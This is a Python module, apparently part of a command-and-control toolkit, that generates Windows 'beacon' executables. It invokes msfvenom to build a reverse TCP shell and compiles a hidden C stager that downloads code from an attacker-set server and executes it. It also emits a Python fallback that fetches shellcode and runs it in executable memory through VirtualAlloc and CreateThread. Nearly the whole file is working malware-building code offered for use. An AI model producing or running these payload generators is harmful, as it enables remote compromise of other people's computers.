"""
EXE Generator — Generate executable payloads
"""

import os
import subprocess
import struct
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class EXEConfig(StagerConfig):
    """EXE configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    platform: str = "windows"
    architecture: str = "x64"
    icon_path: Optional[str] = None
    version_info: Dict[str, str] = field(default_factory=dict)
    use_upx: bool = False


class EXEGenerator:
    """
    Generate executable payloads
    
    Methods:
    - Msfvenom EXE
    - Custom C EXE
    - Python EXE (PyInstaller)
    - C# EXE
    """
    
    def __init__(self, config: Optional[EXEConfig] = None):
        self.config = config or EXEConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[EXEConfig] = None) -> Tuple[str, bytes]:
        """
        Generate an executable payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        # Try msfvenom
        if self._check_msfvenom():
            return self._generate_msfvenom()
        
        # Try mingw
        if self._check_mingw():
            return self._generate_mingw()
        
        # Fallback to Python
        return self._generate_python()
    
    def _check_msfvenom(self) -> bool:
        try:
            subprocess.run(["msfvenom", "--version"], capture_output=True, check=False)
            return True
        except:
            return False
    
    def _check_mingw(self) -> bool:
        try:
            subprocess.run(["x86_64-w64-mingw32-gcc", "--version"], capture_output=True, check=False)
            return True
        except:
            return False
    
    def _generate_msfvenom(self) -> Tuple[str, bytes]:
        """Generate EXE using msfvenom"""
        lhost = self.config.lhost
        lport = self.config.lport
        arch = self.config.architecture
        output_path = os.path.join(self.config.output_dir, "beacon.exe")
        
        payload = f"{arch}/windows/shell_reverse_tcp"
        cmd = [
            "msfvenom",
            "-p", payload,
            f"LHOST={lhost}", f"LPORT={lport}",
            "-f", "exe",
            "-o", output_path
        ]
        
        if self.config.use_upx:
            cmd.append("--use-upx")
        
        if self.config.icon_path:
            cmd.extend(["-i", self.config.icon_path])
        
        try:
            subprocess.run(cmd, capture_output=True, check=False)
            if os.path.exists(output_path):
                with open(output_path, 'rb') as f:
                    content = f.read()
                return "beacon.exe", content
        except:
            pass
        
        return self._generate_python()
    
    def _generate_mingw(self) -> Tuple[str, bytes]:
        """Generate EXE using mingw-w64"""
        source = self._create_c_source()
        source_path = os.path.join(self.config.output_dir, "beacon.c")
        output_path = os.path.join(self.config.output_dir, "beacon.exe")
        
        with open(source_path, 'w') as f:
            f.write(source)
        
        cmd = [
            "x86_64-w64-mingw32-gcc",
            source_path,
            "-o", output_path,
            "-O2", "-s", "-static", "-mwindows",
            "-lwininet", "-lws2_32", "-ladvapi32", "-lcrypt32"
        ]
        
        try:
            subprocess.run(cmd, capture_output=True, check=False)
            if os.path.exists(output_path):
                with open(output_path, 'rb') as f:
                    content = f.read()
                return "beacon.exe", content
        except:
            pass
        
        return self._generate_python()
    
    def _create_c_source(self) -> str:
        """Create C source for EXE"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        return f'''
#include <windows.h>
#include <wininet.h>
#include <stdio.h>

#define SERVER "{lhost}"
#define PORT {lport}
#define PATH "/beacon/"

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
                   LPSTR lpCmdLine, int nCmdShow) {{
    char url[256];
    HINTERNET hSession, hConnect;
    char buffer[4096];
    DWORD bytes_read;
    
    sprintf(url, "http://%s:%d/beacon/stager", SERVER, PORT);
    
    hSession = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hSession) return 0;
    
    hConnect = InternetOpenUrlA(hSession, url, NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (!hConnect) {{
        InternetCloseHandle(hSession);
        return 0;
    }}
    
    if (InternetReadFile(hConnect, buffer, sizeof(buffer), &bytes_read) && bytes_read > 0) {{
        // Execute payload (simplified)
        // In production, this would load and execute shellcode
        ((void(*)())buffer)();
    }}
    
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hSession);
    return 0;
}}
'''
    
    def _generate_python(self) -> Tuple[str, bytes]:
        """Generate Python-based EXE fallback"""
        code = f'''
import requests
import ctypes
import base64
import time

SERVER = "{self.config.lhost}"
PORT = {self.config.lport}

def main():
    try:
        url = f"http://{{SERVER}}:{{PORT}}/beacon/stager"
        payload = requests.get(url).content
        
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        kernel32.VirtualAlloc.restype = ctypes.c_void_p
        kernel32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.c_uint32]
        
        ptr = kernel32.VirtualAlloc(0, len(payload), 0x3000, 0x40)
        ctypes.memmove(ptr, payload, len(payload))
        
        kernel32.CreateThread.restype = ctypes.c_void_p
        kernel32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.c_void_p]
        
        thread = kernel32.CreateThread(0, 0, ptr, 0, 0, 0)
        if thread:
            kernel32.WaitForSingleObject(thread, 0xFFFFFFFF)
    except:
        pass

if __name__ == "__main__":
    main()
'''
        return "beacon.py", code.encode()
